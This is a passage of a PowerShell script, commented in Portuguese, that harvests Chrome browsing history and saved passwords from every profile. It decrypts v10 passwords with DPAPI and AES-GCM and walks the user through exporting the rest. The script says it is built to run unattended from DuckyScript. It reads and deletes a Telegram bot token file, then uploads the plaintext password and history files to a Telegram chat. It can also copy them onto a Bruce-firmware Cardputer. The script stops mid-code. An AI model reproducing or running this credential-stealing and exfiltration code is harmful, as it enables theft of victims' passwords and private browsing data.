<#
.SYNOPSIS
Exporta o histórico de navegação e as credenciais salvas do Google Chrome no Windows.

.DESCRIPTION
Gera, em uma pasta local protegida, os arquivos:
  - historico.csv  uma linha por visita, de todos os perfis encontrados (Default, Profile 2...)
  - senhas.csv     senhas salvas (CSV oficial do Chrome + entradas v10 decifradas via DPAPI)
  - resumo.txt     contagens e avisos (sem nenhum segredo)

O Chrome atual protege a maioria das senhas com App-Bound Encryption (v20), que só o
próprio Chrome consegue decifrar. Por isso as senhas v20 são obtidas pela exportação
oficial do Chrome (chrome://password-manager/settings), com confirmação do Windows.
As senhas antigas em formato v10 são decifradas diretamente pelo script (DPAPI + AES-GCM).

Requer PowerShell 7+ (pwsh) e Google Chrome instalado.
O script NÃO faz nenhuma pergunta (não usa Read-Host): pode ser executado de forma não
interativa por DuckyScript, agendador de tarefas etc.

Telegram (opcional): se existir C:\Users\Public\tg.txt no formato "TOKEN CHAT_ID" (bot
da API do Telegram), o script lê e APAGA esse arquivo no início (antes das etapas que
podem demorar/falhar), mantém a config só em memória e, no final, envia historico.csv,
senhas.csv e resumo.txt via sendDocument para o chat informado. Sem config válida, não
envia nada. Por padrão (sem tg.txt) nada é enviado para a rede.

Códigos de saída:
  0 = concluído (com CSV oficial, com -SenhasCsv, ou com -PularExportChrome)
  2 = concluído, mas nenhum CSV novo do Chrome apareceu em Downloads durante a espera
      (senhas.csv fica só com as senhas v10 decifradas diretamente)
  1 = erro fatal

.PARAMETER PastaSaida
Pasta de destino. Padrão: Área de Trabalho do usuário\export-chrome-<data-hora>.

.PARAMETER SenhasCsv
Caminho de um ou mais CSVs já exportados pelo Chrome (name,url,username,password,note),
separados por vírgula. Quando informado, o script não espera download.

.PARAMETER PularExportChrome
Não abre o Chrome nem espera o CSV oficial; exporta apenas as senhas v10 decifráveis
diretamente e o histórico.

.PARAMETER Perfis
Perfis do Chrome a processar (ex.: 'Default','Profile 2'). Padrão: todos os encontrados.

.PARAMETER TimeoutExportSegundos
Tempo máximo de espera pelo CSV em Downloads (padrão 180).

.PARAMETER ApagarCsvExportado
Se o CSV oficial for detectado em Downloads, apaga esse arquivo após a leitura bem-sucedida.

.PARAMETER EnviarParaCardputer
Depois de gerar os arquivos, aguarda o SD do Cardputer ADV aparecer como unidade USB
(Mass Storage do Bruce; dispositivo USB "ESP32 BRUCE") e copia a pasta
export-chrome-<data> para a raiz do SD. No Cardputer, abra Files > Mass Storage.
O script não pede nada: se a unidade não aparecer dentro do timeout, avisa e termina.

.PARAMETER TimeoutCardputerSegundos
Tempo de espera pelo Mass Storage do Cardputer quando -EnviarParaCardputer é usado (padrão 60).

.PARAMETER CardputerUnidade
Força a unidade de destino do Cardputer (ex.: 'E:' ou 'E:\'); útil se a detecção automática
não achar o dispositivo. Sem este parâmetro, detecta pelo USB VEN_ESP32&PROD_BRUCE.

.EXAMPLE
pwsh -NoProfile -File .\exportar-chrome.ps1

.EXAMPLE
pwsh -NoProfile -File .\exportar-chrome.ps1 -SenhasCsv "$env:USERPROFILE\Downloads\Chrome Passwords.csv"

.EXAMPLE
pwsh -NoProfile -File .\exportar-chrome.ps1 -SenhasCsv "C:\perfil1.csv", "C:\perfil2.csv"
#>

[CmdletBinding()]
param(
    [string]$PastaSaida = '',
    [string[]]$SenhasCsv = @(),
    [switch]$PularExportChrome,
    [string[]]$Perfis = @(),
    [int]$TimeoutExportSegundos = 180,
    [string]$ChromeUserDataDir = (Join-Path $env:LOCALAPPDATA 'Google\Chrome\User Data'),
    [switch]$ApagarCsvExportado,
    [switch]$EnviarParaCardputer,
    [int]$TimeoutCardputerSegundos = 60,
    [string]$CardputerUnidade = ''
)

# Se for iniciado pelo Windows PowerShell 5.1 (ex.: "Executar com PowerShell" ou
# um terminal antigo), relança automaticamente no PowerShell 7 (pwsh), que é exigido
# para AES-GCM e para os parâmetros de exportação usados aqui.
if ($PSVersionTable.PSVersion.Major -lt 7) {
    $pwshExe = $null
    $cmdPwsh = Get-Command pwsh.exe -ErrorAction SilentlyContinue
    if ($cmdPwsh) { $pwshExe = $cmdPwsh.Source }
    if (-not $pwshExe) {
        $candidato = Join-Path $env:ProgramFiles 'PowerShell\7\pwsh.exe'
        if (Test-Path -LiteralPath $candidato) { $pwshExe = $candidato }
    }
    if ($pwshExe) {
        $a = @('-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', $PSCommandPath)
        foreach ($kv in $PSBoundParameters.GetEnumerator()) {
            if ($kv.Value -is [System.Management.Automation.SwitchParameter]) {
                if ($kv.Value.IsPresent) { $a += "-$($kv.Key)" }
            } elseif ($kv.Value -is [System.Collections.IEnumerable] -and $kv.Value -isnot [string]) {
                foreach ($item in $kv.Value) { $a += "-$($kv.Key)"; $a += [string]$item }
            } else {
                $a += "-$($kv.Key)"; $a += [string]$kv.Value
            }
        }
        & $pwshExe @a
        exit $LASTEXITCODE
    }
    Write-Error 'Este script requer PowerShell 7+ (pwsh). Instale em https://aka.ms/powershell e rode de novo.'
    exit 1
}

Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'
$ProgressPreference = 'SilentlyContinue'
try { [Console]::OutputEncoding = [System.Text.Encoding]::UTF8 } catch { }

# ---------------------------------------------------------------------------
# Telegram (opcional): le e apaga imediatamente C:\Users\Public\tg.txt
# A config fica apenas em memoria; o arquivo e removido antes das etapas
# que podem demorar ou falhar. Mesmo padrao dos scripts SMB do repositorio.
# ---------------------------------------------------------------------------
$telegramConfigPath = 'C:\Users\Public\tg.txt'
$telegramStatus = 'nao configurado'
$telegramToken = $null
$telegramChatId = $null
if (Test-Path -LiteralPath $telegramConfigPath -PathType Leaf) {
    $telegramConfig = $null
    try {
        $telegramConfig = Get-Content -LiteralPath $telegramConfigPath -Raw -ErrorAction Stop
    }
    catch {
        $telegramStatus = "erro ao ler config: $($_.Exception.Message)"
    }
    finally {
        Remove-Item -LiteralPath $telegramConfigPath -Force -ErrorAction SilentlyContinue
    }
    if ($telegramConfig) {
        $telegramParts = @($telegramConfig.Trim() -split '\s+|\|' | Where-Object { $_ })
        if (($telegramParts.Count -ge 2) -and
            ($telegramParts[0] -match '^\d+:[A-Za-z0-9_-]+$') -and
            ($telegramParts[1] -match '^-?\d+$')) {
            $telegramToken = $telegramParts[0]
            $telegramChatId = $telegramParts[1]
            $telegramStatus = 'config carregada (arquivo apagado)'
        }
        else {
            $telegramStatus = 'config invalida (use: TOKEN CHAT_ID)'
        }
    }
}

# ---------------------------------------------------------------------------
# Acesso ao SQLite pelo winsqlite3.dll nativo do Windows (sem dependências)
# ---------------------------------------------------------------------------
$sqliteSource = @'
using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Text;

public static class WinSqlite
{
    private const string Dll = "winsqlite3.dll";
    private const int SQLITE_OK = 0, SQLITE_ROW = 100, SQLITE_DONE = 101;
    private const int SQLITE_INTEGER = 1, SQLITE_FLOAT = 2, SQLITE_TEXT = 3, SQLITE_BLOB = 4, SQLITE_NULL = 5;

    [DllImport(Dll, CallingConvention = CallingConvention.Cdecl)] private static extern int sqlite3_open_v2(byte[] filename, out IntPtr db, int flags, IntPtr vfs);
    [DllImport(Dll, CallingConvention = CallingConvention.Cdecl)] private static extern int sqlite3_close_v2(IntPtr db);
    [DllImport(Dll, CallingConvention = CallingConvention.Cdecl)] private static extern int sqlite3_busy_timeout(IntPtr db, int ms);
    [DllImport(Dll, CallingConvention = CallingConvention.Cdecl)] private static extern int sqlite3_prepare_v2(IntPtr db, byte[] sql, int nByte, out IntPtr stmt, IntPtr tail);
    [DllImport(Dll, CallingConvention = CallingConvention.Cdecl)] private static extern int sqlite3_step(IntPtr stmt);
    [DllImport(Dll, CallingConvention = CallingConvention.Cdecl)] private static extern int sqlite3_finalize(IntPtr stmt);
    [DllImport(Dll, CallingConvention = CallingConvention.Cdecl)] private static extern int sqlite3_column_count(IntPtr stmt);
    [DllImport(Dll, CallingConvention = CallingConvention.Cdecl)] private static extern IntPtr sqlite3_column_name(IntPtr stmt, int col);
    [DllImport(Dll, CallingConvention = CallingConvention.Cdecl)] private static extern int sqlite3_column_type(IntPtr stmt, int col);
    [DllImport(Dll, CallingConvention = CallingConvention.Cdecl)] private static extern IntPtr sqlite3_column_text(IntPtr stmt, int col);
    [DllImport(Dll, CallingConvention = CallingConvention.Cdecl)] private static extern IntPtr sqlite3_column_blob(IntPtr stmt, int col);
    [DllImport(Dll, CallingConvention = CallingConvention.Cdecl)] private static extern int sqlite3_column_bytes(IntPtr stmt, int col);
    [DllImport(Dll, CallingConvention = CallingConvention.Cdecl)] private static extern long sqlite3_column_int64(IntPtr stmt, int col);
    [DllImport(Dll, CallingConvention = CallingConvention.Cdecl)] private static extern double sqlite3_column_double(IntPtr stmt, int col);
    [DllImport(Dll, CallingConvention = CallingConvention.Cdecl)] private static extern IntPtr sqlite3_errmsg(IntPtr db);

    public static List<Dictionary<string, object>> Query(string path, string sql)
    {
        var result = new List<Dictionary<string, object>>();
        IntPtr db;
        byte[] pathBytes = Encoding.UTF8.GetBytes(path + "\0");
        // 2 = SQLITE_OPEN_READWRITE (a cópia fica em pasta temporária; permite recuperar WAL)
        int rc = sqlite3_open_v2(pathBytes, out db, 2, IntPtr.Zero);
        if (rc != SQLITE_OK)
        {
            string msg = (db != IntPtr.Zero) ? Marshal.PtrToStringUTF8(sqlite3_errmsg(db)) : "";
            if (db != IntPtr.Zero) sqlite3_close_v2(db);
            throw new InvalidOperationException("Não foi possível abrir o banco SQLite (código " + rc + "): " + msg);
        }
        try
        {
            sqlite3_busy_timeout(db, 3000);
            IntPtr stmt;
            byte[] sqlBytes = Encoding.UTF8.GetBytes(sql + "\0");
            rc = sqlite3_prepare_v2(db, sqlBytes, sqlBytes.Length, out stmt, IntPtr.Zero);
            if (rc != SQLITE_OK)
                throw new InvalidOperationException("SQL inválido (" + rc + "): " + Marshal.PtrToStringUTF8(sqlite3_errmsg(db)));
            try
            {
                int n = sqlite3_column_count(stmt);
                string[] names = new string[n];
                for (int i = 0; i < n; i++) names[i] = Marshal.PtrToStringUTF8(sqlite3_column_name(stmt, i));
                while ((rc = sqlite3_step(stmt)) == SQLITE_ROW)
                {
                    var row = new Dictionary<string, object>(StringComparer.Ordinal);
                    for (int i = 0; i < n; i++)
                    {
                        int type = sqlite3_column_type(stmt, i);
                        object value;
                        switch (type)
                        {
                            case SQLITE_NULL:
                                value = null;
                                break;
                            case SQLITE_INTEGER:
                                value = sqlite3_column_int64(stmt, i);
                                break;
                            case SQLITE_FLOAT:
                                value = sqlite3_column_double(stmt, i);
                                break;
                            case SQLITE_BLOB:
                                {
                                    int len = sqlite3_column_bytes(stmt, i);
                                    byte[] buf = new byte[len];
                                    if (len > 0)
                                    {
                                        IntPtr p = sqlite3_column_blob(stmt, i);
                                        Marshal.Copy(p, buf, 0, len);
                                    }
                                    value = buf;
                                    break;
                                }
                            default:
                                {
                                    int len = sqlite3_column_bytes(stmt, i);
                                    byte[] buf = new byte[len];
                                    if (len > 0)
                                    {
                                        IntPtr p = sqlite3_column_text(stmt, i);
                                        Marshal.Copy(p, buf, 0, len);
                                    }
                                    value = Encoding.UTF8.GetString(buf);
                                    break;
                                }
                        }
                        row[names[i]] = value;
                    }
                    result.Add(row);
                }
                if (rc != SQLITE_DONE)
                    throw new InvalidOperationException("Erro ao ler resultado (" + rc + "): " + Marshal.PtrToStringUTF8(sqlite3_errmsg(db)));
            }
            finally { sqlite3_finalize(stmt); }
        }
        finally { sqlite3_close_v2(db); }
        return result;
    }
}
'@

# ---------------------------------------------------------------------------
# Funções auxiliares
# ---------------------------------------------------------------------------
function Copy-ArquivoCompartilhado {
    param([string]$Origem, [string]$Destino)
    $in = [System.IO.FileStream]::new($Origem, [System.IO.FileMode]::Open, [System.IO.FileAccess]::Read, [System.IO.FileShare]::ReadWrite)
    try {
        $out = [System.IO.FileStream]::new($Destino, [System.IO.FileMode]::Create, [System.IO.FileAccess]::Write, [System.IO.FileShare]::None)
        try { $in.CopyTo($out) } finally { $out.Dispose() }
    } finally { $in.Dispose() }
}

function Copy-ArquivoSqlite {
    param([string]$Origem, [string]$Destino)
    Copy-ArquivoCompartilhado -Origem $Origem -Destino $Destino
    foreach ($ext in @('-wal', '-shm')) {
        $src = "$Origem$ext"
        if (Test-Path -LiteralPath $src) {
            try { Copy-ArquivoCompartilhado -Origem $src -Destino "$Destino$ext" }
            catch { Write-Verbose "Não copiei $src : $($_.Exception.Message)" }
        }
    }
}

function Get-ChaveDpapi {
    param([string]$LocalStatePath)
    if (-not (Test-Path -LiteralPath $LocalStatePath -PathType Leaf)) { return $null }
    $ls = Get-Content -LiteralPath $LocalStatePath -Raw -Encoding UTF8 | ConvertFrom-Json
    $enc = $null
    if ($ls.PSObject.Properties['os_crypt'] -and $ls.os_crypt.PSObject.Properties['encrypted_key']) {
        $enc = [string]$ls.os_crypt.encrypted_key
    }
    if (-not $enc) { return $null }
    $blob = [Convert]::FromBase64String($enc)
    if ($blob.Length -le 5 -or [System.Text.Encoding]::ASCII.GetString($blob, 0, 5) -ne 'DPAPI') { return $null }
    $protegido = [byte[]]::new($blob.Length - 5)
    [Array]::Copy($blob, 5, $protegido, 0, $protegido.Length)
    try {
        $chave = [System.Security.Cryptography.ProtectedData]::Unprotect($protegido, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
        if ($null -eq $chave -or $chave.Length -ne 32) { return $null }
        return ,$chave
    } catch {
        Write-Warning "Não foi possível desproteger a chave DPAPI do Chrome: $($_.Exception.Message)"
        return $null
    }
}

function ConvertFrom-BlobV10 {
    param([byte[]]$Blob, [byte[]]$Chave)
    if ($null -eq $Blob -or $Blob.Length -lt 31) { throw 'Blob v10 curto demais.' }
    if ($Blob[0] -ne 0x76 -or $Blob[1] -ne 0x31 -or $Blob[2] -ne 0x30) { throw 'Blob não começa com v10.' }
    $nonce = [byte[]]::new(12)
    [Array]::Copy($Blob, 3, $nonce, 0, 12)
    $tagLen = 16
    $ctLen = $Blob.Length - 3 - 12 - $tagLen
    $ct = [byte[]]::new($ctLen)
    [Array]::Copy($Blob, 15, $ct, 0, $ctLen)
    $tag = [byte[]]::new($tagLen)
    [Array]::Copy($Blob, $Blob.Length - $tagLen, $tag, 0, $tagLen)
    $plain = [byte[]]::new($ctLen)
    $aes = [System.Security.Cryptography.AesGcm]::new($Chave, 16)
    try { $aes.Decrypt($nonce, $ct, $tag, $plain) } finally { $aes.Dispose() }
    return [System.Text.Encoding]::UTF8.GetString($plain)
}

function Get-PerfisChrome {
    param([string]$UserDataDir, [string[]]$Filtro)
    if (-not (Test-Path -LiteralPath $UserDataDir -PathType Container)) {
        throw "Pasta de dados do Chrome não encontrada: $UserDataDir"
    }
    $todos = @(Get-ChildItem -LiteralPath $UserDataDir -Directory -ErrorAction Stop | Where-Object { $_.Name -eq 'Default' -or $_.Name -like 'Profile *' })
    if ($Filtro -and $Filtro.Count -gt 0) {
        foreach ($f in $Filtro) {
            $achou = @($todos | Where-Object { $_.Name -eq $f })
            if ($achou.Count -eq 0) { Write-Warning "Perfil não encontrado: $f" }
        }
        $todos = @($todos | Where-Object { $Filtro -contains $_.Name })
    }
    if ($todos.Count -eq 0) { throw 'Nenhum perfil do Chrome encontrado.' }
    $ordenados = @($todos | Sort-Object @{ Expression = {
        if ($_.Name -eq 'Default') { 0 }
        elseif ($_.Name -match '^Profile (\d+)$') { [int]$Matches[1] }
        else { 999 }
    } })
    return $ordenados
}

function Get-HistoricoPerfil {
    param([string]$Perfil, [string]$CaminhoHistory, [string]$TempDir)
    $seguro = ($Perfil -replace '[^A-Za-z0-9_-]', '_')
    $copia = Join-Path $TempDir "History-$seguro"
    Copy-ArquivoSqlite -Origem $CaminhoHistory -Destino $copia
    $sql = @'
SELECT
  CAST((v.visit_time - 11644473600000000) / 1000000 AS INTEGER) AS epoch,
  COALESCE(u.title, '') AS titulo,
  COALESCE(u.url, '') AS url
FROM visits v
JOIN urls u ON u.id = v.url
ORDER BY v.visit_time DESC
'@
    $rows = [WinSqlite]::Query($copia, $sql)
    foreach ($r in $rows) {
        $epoch = [long]$r['epoch']
        $dataHora = ''
        if ($epoch -gt 0) {
            $dataHora = [DateTimeOffset]::FromUnixTimeSeconds($epoch).ToLocalTime().ToString('yyyy-MM-dd HH:mm:ss')
        }
        [pscustomobject]@{
            epoch     = $epoch
            data_hora = $dataHora
            perfil    = $Perfil
            titulo    = [string]$r['titulo']
            url       = [string]$r['url']
        }
    }
}

function Get-SenhasDiretasPerfil {
    param([string]$Perfil, [string]$PastaPerfil, [string]$TempDir, [byte[]]$ChaveDpapi)
    $itens = [System.Collections.Generic.List[object]]::new()
    $v10 = 0; $v20 = 0; $semSenha = 0; $falhas = 0; $outros = 0
    $bases = @(
        @{ Nome = 'Login Data'; Rotulo = 'perfil' }
        @{ Nome = 'Login Data For Account'; Rotulo = 'conta' }
    )
    $seguro = ($Perfil -replace '[^A-Za-z0-9_-]', '_')
    foreach ($base in $bases) {
        $src = Join-Path $PastaPerfil $base.Nome
        if (-not (Test-Path -LiteralPath $src -PathType Leaf)) { continue }
        $copia = Join-Path $TempDir ("Login-$seguro-" + ($base.Rotulo))
        try { Copy-ArquivoSqlite -Origem $src -Destino $copia }
        catch { Write-Warning "Não consegui copiar '$($base.Nome)' do perfil $Perfil`: $($_.Exception.Message)"; continue }
        try {
            $rows = [WinSqlite]::Query($copia, 'SELECT origin_url, username_value, password_value, signon_realm, blacklisted_by_user FROM logins')
        } catch {
            Write-Warning "Não consegui ler '$($base.Nome)' do perfil $Perfil`: $($_.Exception.Message)"
            continue
        }
        foreach ($row in $rows) {
            if ([long]$row['blacklisted_by_user'] -eq 1) { continue }
            $blob = $row['password_value']
            if ($null -eq $blob) { $semSenha++; continue }
            [byte[]]$bytes = $blob
            if ($bytes.Length -eq 0) { $semSenha++; continue }
            $prefixo = ''
            if ($bytes.Length -ge 3) { $prefixo = [System.Text.Encoding]::ASCII.GetString($bytes, 0, 3) }
            if ($prefixo -eq 'v10') {
                if ($null -eq $ChaveDpapi) { $falhas++; continue }
                try {
                    $senha = ConvertFrom-BlobV10 -Blob $bytes -Chave $ChaveDpapi
                    $url = [string]$row['origin_url']
                    $nome = ''
                    try { if ($url) { $nome = ([uri]$url).Host } } catch { }
                    if (-not $nome) { $nome = [string]$row['signon_realm'] }
                    $itens.Add([pscustomobject]@{
                        nome    = $nome
                        url     = $url
                        usuario = [string]$row['username_value']
                        senha   = $senha
                        nota    = ''
                        origem  = 'direto-v10'
                        perfil  = $Perfil
                    })
                    $v10++
                } catch {
                    $falhas++
                    Write-Verbose "Falha ao decifrar senha v10 ($Perfil): $($_.Exception.Message)"
                }
            } elseif ($prefixo -eq 'v20') {
                $v20++
            } else {
                $outros++
            }
        }
    }
    $ordenados = @($itens | Sort-Object -Property nome, usuario, url)
    return [pscustomobject]@{ Itens = $ordenados; V10 = $v10; V20 = $v20; SemSenha = $semSenha; Falhas = $falhas; Outros = $outros }
}

function Read-ChromeSenhasCsv {
    param([string]$Caminho)
    $fs = [System.IO.File]::Open($Caminho, [System.IO.FileMode]::Open, [System.IO.FileAccess]::Read, [System.IO.FileShare]::ReadWrite)
    try {
        $buf = [byte[]]::new(4)
        $n = $fs.Read($buf, 0, 4)
    } finally { $fs.Dispose() }
    $enc = 'utf8'
    if ($n -ge 2 -and $buf[0] -eq 0xFF -and $buf[1] -eq 0xFE) { $enc = 'unicode' }
    elseif ($n -ge 2 -and $buf[0] -eq 0xFE -and $buf[1] -eq 0xFF) { $enc = 'bigendianunicode' }
    $rows = @(Import-Csv -LiteralPath $Caminho -Encoding $enc -Header 'c0', 'c1', 'c2', 'c3', 'c4', 'c5', 'c6', 'c7')
    if ($rows.Count -eq 0) { throw "CSV vazio: $Caminho" }
    $primeiro = $rows[0]
    if ([string]$primeiro.c0 -notmatch '^(?i:name|nome)$' -or [string]$primeiro.c1 -notmatch '^(?i:url)$') {
        throw 'O arquivo não parece ser um CSV exportado pelo Chrome (cabeçalho esperado: name,url,username,password,note).'
    }
    for ($i = 1; $i -lt $rows.Count; $i++) {
        $r = $rows[$i]
        $nome = [string]$r.c0
        $url = [string]$r.c1
        $usuario = [string]$r.c2
        $senha = [string]$r.c3
        $nota = [string]$r.c4
        if (-not $nome -and -not $url -and -not $usuario -and -not $senha) { continue }
        [pscustomobject]@{
            nome    = $nome
            url     = $url
            usuario = $usuario
            senha   = $senha
            nota    = $nota
            origem  = 'export-oficial'
            perfil  = 'ativo'
        }
    }
}

function Get-DownloadsDir {
    try {
        $reg = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders'
        $p = (Get-ItemProperty -Path $reg -ErrorAction Stop).'{374DE290-123F-4565-9164-39C4925E467B}'
        if ($p) {
            $expandido = [Environment]::ExpandEnvironmentVariables([string]$p)
            if (Test-Path -LiteralPath $expandido -PathType Container) { return $expandido }
        }
    } catch { }
    return (Join-Path $env:USERPROFILE 'Downloads')
}

function Invoke-ExportacaoChrome {
    param([int]$TimeoutSegundos = 180, [string]$DownloadsDir)
    if (-not (Test-Path -LiteralPath $DownloadsDir -PathType Container)) {
        Write-Warning "Pasta Downloads não encontrada: $DownloadsDir"
        return $null
    }
    $antes = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    foreach ($f in @(Get-ChildItem -LiteralPath $DownloadsDir -Filter '*.csv' -File -ErrorAction SilentlyContinue)) {
        [void]$antes.Add($f.FullName)
    }
    # O Chrome ignora URLs chrome:// passadas na linha de comando (abre a aba nova),
    # então o endereço vai para a área de transferência e o usuário cola na barra de endereço.
    $copiou = $false
    try { Set-Clipboard -Value 'chrome://password-manager/settings'; $copiou = $true } catch { }
    Write-Host ''
    Write-Host '================================================================' -ForegroundColor Cyan
    Write-Host ' SENHAS PROTEGIDAS (v20) - AÇÃO NECESSÁRIA NO CHROME' -ForegroundColor Cyan
    Write-Host '================================================================' -ForegroundColor Cyan
    Write-Host 'No Chrome (abra-o se precisar):' -ForegroundColor Yellow
    Write-Host '  1. Abra uma nova aba (Ctrl+T).' -ForegroundColor Yellow
    Write-Host '  2. Cole o endereço abaixo (Ctrl+V) e pressione Enter:' -ForegroundColor Yellow
    Write-Host '       chrome://password-manager/settings' -ForegroundColor White
    if ($copiou) { Write-Host '     (já está na área de transferência)' -ForegroundColor DarkGray }
    Write-Host '  3. Clique em "Exportar senhas" (ou "Download file").' -ForegroundColor Yellow
    Write-Host '  4. Confirme com a senha do Windows/Hello (é o Chrome pedindo, não este script).' -ForegroundColor Yellow
    Write-Host "  5. Salve o CSV em $DownloadsDir (se aparecer 'Salvar como', escolha essa pasta)." -ForegroundColor Yellow
    Write-Host 'O script não faz perguntas: detecta o CSV sozinho e termina. NÃO feche esta janela (Ctrl+C cancela).' -ForegroundColor DarkGray
    Write-Host "Aguardando um CSV novo em $DownloadsDir por até $TimeoutSegundos s..." -ForegroundColor DarkGray

    $prazo = (Get-Date).AddSeconds($TimeoutSegundos)
    while ((Get-Date) -lt $prazo) {
        Start-Sleep -Milliseconds 1500
        $novos = @(Get-ChildItem -LiteralPath $DownloadsDir -Filter '*.csv' -File -ErrorAction SilentlyContinue |
            Where-Object { -not $antes.Contains($_.FullName) })
        foreach ($f in $novos) {
            try {
                $tam1 = $f.Length
                if ($tam1 -eq 0) { continue }
                Start-Sleep -Milliseconds 500
                $f.Refresh()
                if ($f.Length -ne $tam1) { continue }
                $itens = @(Read-ChromeSenhasCsv -Caminho $f.FullName)
                if ($itens.Count -eq 0) {
                    Write-Warning "O CSV '$($f.Name)' veio sem nenhuma senha (só cabeçalho); aguardando outro. Confira se exportou do perfil certo."
                    [void]$antes.Add($f.FullName)
                    continue
                }
                Write-Host "CSV detectado: $($f.FullName) ($($itens.Count) senhas)" -ForegroundColor Green
                return [pscustomobject]@{ Arquivo = $f.FullName; Itens = $itens }
            } catch {
                Write-Verbose "CSV candidato ignorado ($($f.Name)): $($_.Exception.Message)"
                [void]$antes.Add($f.FullName)
            }
        }
    }
    Write-Warning "Tempo esgotado aguardando o CSV em $DownloadsDir. Nenhum CSV oficial foi carregado (o script não pergunta nada; use -SenhasCsv para aproveitar um CSV salvo em outro lugar)."
    return $null
}

function Export-CsvComCabecalho {
    param([object[]]$Dados, [string[]]$Colunas, [string]$Caminho)
    $itens = @($Dados)
    if ($itens.Count -gt 0) {
        $itens | Select-Object -Property $Colunas | Export-Csv -LiteralPath $Caminho -NoTypeInformation -Encoding utf8BOM
    } else {
        $linha = ($Colunas | ForEach-Object { '"' + $_ + '"' }) -join ','
        [System.IO.File]::WriteAllText($Caminho, $linha + "`r`n", [System.Text.UTF8Encoding]::new($true))
    }
}

function Restrict-PastaAoUsuario {
    param([string]$Pasta)
    try {
        $sid = [System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value
        & icacls.exe $Pasta /inheritance:r /grant:r "*${sid}:(OI)(CI)F" 2>&1 | Out-Null
        if ($LASTEXITCODE -ne 0) {
            Write-Warning "Não consegui restringir as permissões da pasta de saída (icacls retornou $LASTEXITCODE)."
        }
    } catch {
        Write-Warning "Não consegui restringir as permissões da pasta de saída: $($_.Exception.Message)"
    }
}

function Send-TelegramArquivos {
    param(
        [string]$Token,
        [string]$ChatId,
        [string[]]$Arquivos,
        [string]$LegendaPrefixo = '',
        [string]$ApiBase = 'https://api.telegram.org'
    )
    $enviados = 0
    $falhas = 0
    $ultimoErro = ''
    foreach ($caminho in @($Arquivos)) {
        if (-not (Test-Path -LiteralPath $caminho -PathType Leaf)) { continue }
        $item = Get-Item -LiteralPath $caminho
        $legenda = $item.Name
        if ($LegendaPrefixo) { $legenda = "$LegendaPrefixo - $($item.Name)" }
        try {
            $resp = Invoke-RestMethod -Uri "$($ApiBase.TrimEnd('/'))/bot$Token/sendDocument" -Method Post -Form @{
                chat_id  = $ChatId
                caption  = $legenda
                document = $item
            } -TimeoutSec 120 -ErrorAction Stop
            if ($resp -and $resp.ok) { $enviados++ }
            else { $falhas++; $ultimoErro = 'resposta inesperada da API' }
        } catch {
            $falhas++
            $mensagem = [string]$_.Exception.Message
            if ($Token) { $mensagem = $mensagem.Replace($Token, '***') }
            $ultimoErro = $mensagem
        }
    }
    if ($falhas -eq 0 -and $enviados -gt 0) { return 'enviado' }
    if ($enviados -gt 0) { return "parcial ($enviados ok, $falhas falha(s): $ultimoErro)" }
    if ($falhas -gt 0) { return "falha no envio: $ultimoErro" }
    return 'nenhum arquivo para enviar'
}

function Get-UnidadeCardputer {
    param([string]$Forcar = '')
    if ($Forcar) {
        $raiz = $Forcar.Trim()
        if ($raiz -match '^[A-Za-z]$') { $raiz = "${raiz}:\" }
        elseif ($raiz -match '^[A-Za-z]:$') { $raiz = "$raiz\" }
        if (Test-Path -LiteralPath $raiz -PathType Container) {
            return [pscustomobject]@{ Raiz = ($raiz.TrimEnd('\') + '\'); Modelo = 'informada'; Pnp = '' }
        }
        return $null
    }
    try {
        $discos = @(Get-CimInstance -ClassName Win32_DiskDrive -ErrorAction Stop | Where-Object {
            ($_.PNPDeviceID -match 'VEN_ESP32&PROD_BRUCE') -or
            (($_.Model -match 'BRUCE') -and (($_.PNPDeviceID -like 'USBSTOR*') -or ($_.InterfaceType -eq 'USB')))
        })
        foreach ($disco in $discos) {
            $particoes = @(Get-CimAssociatedInstance -InputObject $disco -ResultClassName Win32_DiskPartition -ErrorAction SilentlyContinue)
            foreach ($part in $particoes) {
                $logicos = @(Get-CimAssociatedInstance -InputObject $part -ResultClassName Win32_LogicalDisk -ErrorAction SilentlyContinue)
                foreach ($ld in $logicos) {
                    if ($ld.DeviceID) {
                        $letra = ([string]$ld.DeviceID).TrimEnd('\')
                        if (Test-Path -LiteralPath ($letra + '\') -PathType Container) {
                            return [pscustomobject]@{ Raiz = ($letra + '\'); Modelo = [string]$disco.Model; Pnp = [string]$disco.PNPDeviceID }
                        }
                    }
                }
            }
        }
    } catch {
        Write-Verbose "Busca pelo Cardputer falhou: $($_.Exception.Message)"
    }
    return $null
}

function Copy-ExportParaCardputer {
    param([string]$PastaSaida, [string]$RaizCardputer, [string]$Timestamp)
    $base = $RaizCardputer.TrimEnd('\') + '\'
    $destino = Join-Path $base ("export-chrome-$Timestamp")
    $i = 2
    while (Test-Path -LiteralPath $destino) {
        $destino = Join-Path $base ("export-chrome-$Timestamp-$i")
        $i++
    }
    New-Item -ItemType Directory -Path $destino -Force -ErrorAction Stop | Out-Null
    $arquivos = @(Get-ChildItem -LiteralPath $PastaSaida -File -ErrorAction Stop)
    foreach ($arq in $arquivos) {
        $dst = Join-Path $destino $arq.Name
        Copy-Item -LiteralPath $arq.FullName -Destination $dst -Force -ErrorAction Stop
        $hOrigem = (Get-FileHash -LiteralPath $arq.FullName -Algorithm SHA256).Hash
        $hDestino = (Get-FileHash -LiteralPath $dst -Algorithm SHA256).Hash
        if ($hOrigem -ne $hDestino) { throw "Falha de verificação ao copiar $($arq.Name)." }
    }
    return $destino
}

# ---------------------------------------------------------------------------
# Início
# ---------------------------------------------------------------------------
try { Add-Type -AssemblyName System.Security.Cryptography.ProtectedData -ErrorAction Stop } catch { }
if (-not ('WinSqlite' -as [type])) {
    Add-Type -TypeDefinition $sqliteSource -Language CSharp
}

# Valida o(s) -SenhasCsv antes de qualquer trabalho (falha rápido se caminho/arquivo estiver errado)
$temCsvPre = $false
$senhasOficiaisPre = [System.Collections.Generic.List[object]]::new()
$caminhosCsvPre = [System.Collections.Generic.List[string]]::new()
if ($SenhasCsv -and $SenhasCsv.Count -gt 0) {
    # Aceita tanto um array (-SenhasCsv a.csv, b.csv no PowerShell) quanto uma string
    # separada por vírgulas (-SenhasCsv "a.csv,b.csv" via pwsh -File).
